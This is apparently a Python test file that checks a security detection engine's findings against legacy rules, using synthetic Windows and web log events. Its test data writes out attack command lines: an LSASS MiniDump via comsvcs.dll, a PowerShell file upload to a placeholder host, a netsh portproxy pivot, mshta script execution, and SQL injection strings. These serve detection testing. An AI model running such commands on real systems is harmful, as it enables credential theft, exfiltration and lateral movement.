"""Parity: engine findings must match legacy findings for migrated rules."""
import base64

import pytest
import yaml

from orchestrator.detection_engine import (
    DetectionPackError,
    RuleEngine,
    engine_enabled,
    reset_engine,
)
from orchestrator.evidence import assess_evidence


def _event(command="", image="cmd.exe", parent="cmd.exe", level=0,
           url=None, target_filename=None, target_object=None, event_id="1",
           mitre=None):
    eventdata = {"CommandLine": command, "Image": image, "ParentImage": parent}
    if target_filename:
        eventdata["TargetFilename"] = target_filename
    if target_object:
        eventdata["TargetObject"] = target_object
    data = {"win": {"system": {"eventID": event_id}, "eventdata": eventdata}}
    if url:
        data["url"] = url
    rule = {"id": "test-rule", "level": level, "groups": [], "description": "test alert"}
    if mitre:
        rule["mitre"] = {"id": [mitre]}
    return {
        "timestamp": "2026-11-13T08:00:00Z",
        "agent": {"id": "005", "name": "windows01", "ip": "10.0.0.10"},
        "rule": rule,
        "data": data,
    }


def _assess(monkeypatch, event, enabled, packs="core"):
    monkeypatch.setenv("DETECTION_ENGINE", "1" if enabled else "0")
    monkeypatch.setenv("DETECTION_PACKS", packs)
    reset_engine()
    return assess_evidence(event if isinstance(event, list) else [event])


def _statuses(assessment, kind):
    return [item["status"] for item in assessment["findings"] if item["kind"] == kind]


def _details(assessment, kind):
    return sorted(item["detail"] for item in assessment["findings"] if item["kind"] == kind)


def _kinds(assessment):
    return sorted({item["kind"] for item in assessment["findings"]})


_ENCODED = base64.b64encode("Write-Host 'parity'".encode("utf-16-le")).decode()


CASES = [
    ("network_service_discovery", _event("nmap.exe -sV -p 22 192.0.2.10", image="nmap.exe", level=10)),
    ("nmap_version_check", _event("nmap.exe -V", image="nmap.exe")),
    ("portproxy_pivot", _event(
        "netsh interface portproxy add v4tov4 listenport=2222 connectaddress=192.0.2.10 connectport=22",
        image="netsh.exe", level=10)),
    ("portproxy_inventory", _event("netsh interface portproxy show v4tov4", image="netsh.exe")),
    ("signed_binary_script_execution", _event('mshta.exe "C:\\Users\\Public\\patch.hta"',
                                              image="mshta.exe", level=10)),
    ("powershell_execution", _event("powershell.exe -File update.ps1", image="powershell.exe")),
    ("powershell_execution", _event(f"powershell.exe -enc {_ENCODED}", image="powershell.exe")),
    ("account_discovery", _event("whoami /groups", image="whoami.exe", level=8)),
    ("system_discovery", _event("systeminfo", image="systeminfo.exe", level=8)),
    ("file_discovery", _event("cmd.exe /c dir C:\\ /s")),
    ("local_file_access_command", _event("cmd.exe /c type C:\\notes.txt")),
    ("file_transfer_command", _event(
        "powershell.exe -c \"$b=[IO.File]::ReadAllBytes('C:\\a.zip'); "
        "$c.UploadFile('https://example.test','POST',$b)\"",
        image="powershell.exe")),
    ("web_service_spawned_shell", _event("sh -c id", image="/bin/sh", parent="/usr/sbin/nginx")),
    ("archive_operation", _event("7z.exe a archive.zip notes.txt", image="7z.exe")),
    ("web_injection_attempt", _event(url="/?q=UNION%20SELECT")),
]


@pytest.fixture(autouse=True)
def _reset_engine():
    reset_engine()
    yield
    reset_engine()


def test_engine_is_off_by_default(monkeypatch):
    monkeypatch.delenv("DETECTION_ENGINE", raising=False)
    assert engine_enabled() is False


def test_engine_parity_for_migrated_rules(monkeypatch):
    for kind, event in CASES:
        legacy = _assess(monkeypatch, event, False)
        engine = _assess(monkeypatch, event, True)

        assert _statuses(legacy, kind), f"legacy missing {kind}"
        assert _statuses(engine, kind), f"engine missing {kind}"
        assert _statuses(legacy, kind) == _statuses(engine, kind), kind


def test_engine_detail_parity_for_migrated_rules(monkeypatch):
    """The report must keep the concrete evidence text, not a generic sentence."""
    for kind, event in CASES:
        legacy = _assess(monkeypatch, event, False)
        engine = _assess(monkeypatch, event, True)

        assert _details(legacy, kind), f"legacy missing {kind}"
        assert _details(legacy, kind) == _details(engine, kind), kind


def test_engine_finding_order_matches_legacy(monkeypatch):
    """Report prioritisation tie-breaks on insertion order, so order must match."""
    events = [
        _event("powershell.exe -File update.ps1", image="powershell.exe", mitre="T1059.001"),
        _event("whoami /groups", image="whoami.exe", level=8, mitre="T1033"),
        _event("cmd.exe /c dir C:\\ /s", mitre="T1083"),
        _event("cmd.exe /c type C:\\notes.txt", mitre="T1005"),
    ]

    def shape(assessment):
        return [(f["kind"], f["detail"]) for f in assessment["findings"]]

    assert shape(_assess(monkeypatch, events, False)) == shape(_assess(monkeypatch, events, True))


def test_engine_matches_legacy_for_http_dict_injection(monkeypatch):
    """Injection payload can live in data.http without a url field."""
    event = _event("", image="httpd", event_id="")
    event["data"]["http"] = {"request": "GET /?q=union select 1"}

    legacy = _assess(monkeypatch, event, False)
    engine = _assess(monkeypatch, event, True)

    assert "web_injection_attempt" in _kinds(legacy)
    assert _kinds(legacy) == _kinds(engine)


def test_engine_does_not_match_nmap_substring(monkeypatch):
    """`xnmap.exe` must not be treated as nmap."""
    event = _event("C:\\tools\\xnmap.exe -sV 192.0.2.1", image="xnmap.exe")

    legacy = _assess(monkeypatch, event, False)
    engine = _assess(monkeypatch, event, True)

    assert "network_service_discovery" not in _kinds(legacy)
    assert _kinds(legacy) == _kinds(engine)


def test_engine_matches_legacy_for_portproxy_show(monkeypatch):
    """`portproxy show` is inventory only, not a pivot."""
    event = _event("netsh interface portproxy show v4tov4", image="netsh.exe")

    legacy = _assess(monkeypatch, event, False)
    engine = _assess(monkeypatch, event, True)

    assert _kinds(legacy) == ["portproxy_inventory"]
    assert _kinds(engine) == _kinds(legacy)


def test_unknown_condition_field_is_rejected(tmp_path, monkeypatch):
    """A typo in a rule field must fail at load, not silently never match."""
    pack_dir = tmp_path / "core"
    pack_dir.mkdir()
    (tmp_path / "packs.yaml").write_text(
        yaml.safe_dump({"packs": [{"id": "core", "path": "core"}]}), encoding="utf-8")
    (pack_dir / "process.yaml").write_text(yaml.safe_dump({"rules": [{
        "id": "DET-TYPO",
        "version": 1,
        "provenance": "project",
        "enabled": True,
        "source": "process",
        "description": "typo field",
        "match": {"all": [{"field": "command_lien", "contains": "whoami"}]},
        "finding": {"kind": "account_discovery", "status": "observed"},
    }]}), encoding="utf-8")

    import orchestrator.detection_engine as detection_engine

    monkeypatch.setattr(detection_engine, "DETECTIONS_DIR", tmp_path)
    with pytest.raises(DetectionPackError, match="command_lien"):
        RuleEngine(["core"])


def test_engine_pack_failure_falls_back_to_legacy(monkeypatch):
    """A broken/missing pack must not abort the case; legacy keeps working."""
    event = _event("whoami /groups", image="whoami.exe", level=8)
    legacy = _assess(monkeypatch, event, False)

    monkeypatch.setenv("DETECTION_ENGINE", "1")
    monkeypatch.setenv("DETECTION_PACKS", "does-not-exist")
    reset_engine()
    fallback = assess_evidence([event])

    assert _statuses(fallback, "account_discovery") == _statuses(legacy, "account_discovery")
    assert fallback["findings"] == legacy["findings"]
    assert all("rule_id" not in finding for finding in fallback["findings"])


def test_engine_adds_credential_dump_rule(monkeypatch):
    event = _event(
        "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\lsass.dmp full",
        image="rundll32.exe", level=15,
    )

    legacy = _assess(monkeypatch, event, False)
    engine = _assess(monkeypatch, event, True, packs="core,candidate")

    assert not _statuses(legacy, "credential_dumping")
    assert _statuses(engine, "credential_dumping") == ["critical"]
